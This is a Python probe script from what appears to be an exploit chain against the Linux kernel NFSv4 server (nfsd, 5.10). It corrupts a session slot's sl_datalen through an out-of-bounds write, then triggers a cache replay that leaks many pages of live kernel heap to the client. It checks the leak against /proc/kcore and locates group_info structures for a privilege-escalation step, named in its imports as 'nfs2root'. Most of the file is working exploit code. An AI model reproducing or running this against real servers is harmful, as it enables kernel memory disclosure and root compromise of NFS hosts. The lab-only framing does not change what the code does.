#!/usr/bin/env python3
"""probe_bigwin.py -- is sl_datalen really capped at 4096?  If not, how many
pages of live heap can ONE replay return?  (kcore oracle, lab only)

Why this file exists
--------------------
nfsd4_replay_cache_entry() (fs/nfsd/nfs4state.c, 5.10) is:

    p = xdr_reserve_space(xdr, slot->sl_datalen);
    if (!p) { WARN_ON_ONCE(1); return nfserr_serverfault; }
    xdr_encode_opaque_fixed(p, slot->sl_data, slot->sl_datalen);

There is no comparison against maxresp_cached: sl_datalen is a u32 that the
two-store arm writes through the OOB copy (bytes t+0x40..0x43).  The shipped
instrument used 4096, which is exactly one page, so the OOB read window was
"rest of the slot page + one page".  If 16384 or 65536 is accepted, the window
becomes 4 or 16 pages of live slab heap, and the zero-oracle page hunt no
longer needs the group_info page to be *slot_page+1* -- any page inside the
window can carry it.

This probe: find a 0xF60 target, prime it, arm it with corrupt_tag(DATALEN),
verify the kcore layout, replay exactly once, and compare the blob against
kcore.read(t+0x47, DATALEN) byte for byte.  It also reports how many of the
session's own group_infos fall inside the window (the exploit-relevant
question) and where.

usage: sudo python3 probe_bigwin.py [host] [port] [datalen] [targets]
"""
import os
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
DATALEN = int(sys.argv[3], 0) if len(sys.argv) > 3 else 16384
TARGETS = int(sys.argv[4]) if len(sys.argv) > 4 else 3
VSLOTS = 42
os.environ["AIM_HOST"] = HOST
os.environ["AIM_PORT"] = str(PORT)

import nfs2root_final as F                                       # noqa: E402
import perm_inst1 as P                                           # noqa: E402
import tail_emp as T                                             # noqa: E402
from kcore import KCore                                          # noqa: E402

F.DATALEN = DATALEN
T.DATALEN = DATALEN


def log(msg=""):
    print(msg, flush=True)


def ram_segs(kc):
    return [(lo, hi, off) for lo, hi, off in kc.segs
            if 0xffff800000000000 <= lo < 0xffffc00000000000
            and hi - lo <= 0x800000000]


def scan_range(kc, lo, hi, off, sid, chunk=1 << 25):
    addr = lo
    while addr < hi:
        n = min(chunk, hi - addr)
        kc.f.seek(off + (addr - lo))
        try:
            data = kc.f.read(n)
        except OSError:
            addr += n
            continue
        pos = 0
        while True:
            i = data.find(sid, pos)
            if i < 0:
                break
            cand = addr + i - P.SE_SESSIONID
            if cand >= 0xffff800000000000:
                try:
                    sl = [P.k64(kc.read(cand + P.SE_SLOTS + 8 * k, 8), 0)
                          for k in range(VSLOTS)]
                except ValueError:
                    sl = []
                if sl and all(P.canon(a) for a in sl):
                    return cand
            pos = i + 1
        addr += n
    return None


def find_session(kc, sid):
    for lo, hi, off in ram_segs(kc):
        s = scan_range(kc, lo, hi, off, sid)
        if s:
            return s
    return None


def main():
    log("[*] probe_bigwin %s:%d datalen=%d targets=%d" % (HOST, PORT, DATALEN, TARGETS))
    kc = KCore()
    nf = T.RPC()
    clid = T.exchange_id(nf)
    carrier, _ = T.create_sess(nf, clid, 1)
    for i in range(8):
        T.seq(nf, carrier, i + 1, 0, 0)
    done = 0
    for attempt in range(20):
        if done >= TARGETS:
            break
        sid, _ = T.create_sess(nf, clid, VSLOTS)
        sess = find_session(kc, sid)
        if not sess:
            log("[!] attempt %d: session not found" % attempt)
            continue
        m = T.map_slots(kc, sess, VSLOTS)
        t, w = T.find_tail(m)
        if t is None:
            log("[*] attempt %d: no 0xF60/0xF00 pair (pages=%s)"
                % (attempt, T.page_counts(m)))
            continue
        primed = T.prime(nf, sid, VSLOTS, uid0=5000 + 100 * attempt, gid0=7000)
        m = T.map_slots(kc, sess, VSLOTS)
        taddr = m[t]["addr"]
        waddr = m[w]["addr"]
        log("[*] target: sid=%s sess=%#x t=%d@%#x w=%d@%#x primed=%d"
            % (sid.hex(), sess, t, taddr, w, waddr, primed))
        # two-store arm
        sq_a = P.read_slot(kc, waddr)["seqid"] + 1
        st_a = T.seq(nf, sid, sq_a, 1, w, F.corrupt_tag(DATALEN))[0]
        sq_b = P.read_slot(kc, waddr)["seqid"] + 1
        st_b = T.seq(nf, sid, sq_b, 1, w, F.short_tag(T.GROUP_INFO))[0]
        ta = P.read_slot(kc, taddr)
        okstate = T.slot_ok_for_replay(ta)
        log("    arm status=%s/%s -> kcore datalen=%d status=%#010x opcnt=%d"
            " flags=%#04x uid=%#x gi=%#x replayable=%s"
            % (T.sname(st_a), T.sname(st_b), ta["datalen"], ta["status"],
               ta["opcnt"], ta["flags"], ta["uid"], ta["gi"], okstate))
        if not okstate:
            log("    [!] not replayable, skip")
            continue
        # exactly one replay, seqid read immediately before
        sq = P.read_slot(kc, taddr)["seqid"]
        t0 = time.time()
        st, body, full = T.seq(nf, sid, sq, 1, t)
        dt = time.time() - t0
        blob = full[-DATALEN:] if len(full) >= DATALEN else b""
        kraw = kc.read(taddr + 0x47, DATALEN)
        exact = blob == kraw
        first = next((i for i in range(min(len(blob), len(kraw)))
                      if blob[i] != kraw[i]), None)
        log("    replay status=%s len(full)=%d blob=%d exact_vs_kcore=%s"
            " first_diff=%s %.3fs"
            % (T.sname(st), len(full), len(blob), exact, first, dt))
        # where do the session's own group_infos fall in the window?
        lo, hi = taddr + 0x47, taddr + 0x47 + DATALEN
        inside = []
        for i, s in enumerate(m):
            g = s["gi"]
            if g and lo <= g < hi:
                inside.append((i, g, g - lo))
        ngis = sum(1 for s in m if s["gi"])
        log("    window [%#x,%#x) spans %d page(s); own GIs inside=%d/%d"
            % (lo, hi, ((hi - 1) >> 12) - (lo >> 12) + 1, len(inside), ngis))
        for i, g, off in inside[:10]:
            rank = sum(1 for j, s2 in enumerate(m) if s2["gi"]
                       and s2["gi"] < g)
            log("        slot %2d gi=%#x -> blob+%#x (page+%d) rank=%d"
                % (i, g, off, ((g >> 12) - (taddr >> 12)), rank))
        if inside:
            # consecutive-index run check (what the page hunt needs)
            idx = sorted(i for i, _, _ in inside)
            run = best = 1
            for a, b in zip(idx, idx[1:]):
                run = run + 1 if b == a + 1 else 1
                best = max(best, run)
            log("    longest consecutive-slot run inside the window: %d" % best)
        done += 1
        # leave the target safe: disarm the armed slot
        try:
            sq_d = P.read_slot(kc, waddr)["seqid"] + 1
            T.seq(nf, sid, sq_d, 1, w, T.disarm_tag())
        except (OSError, RuntimeError, ValueError) as exc:
            log("    disarm: %r" % (exc,))
    return 0 if done else 5


if __name__ == "__main__":
    sys.exit(main())
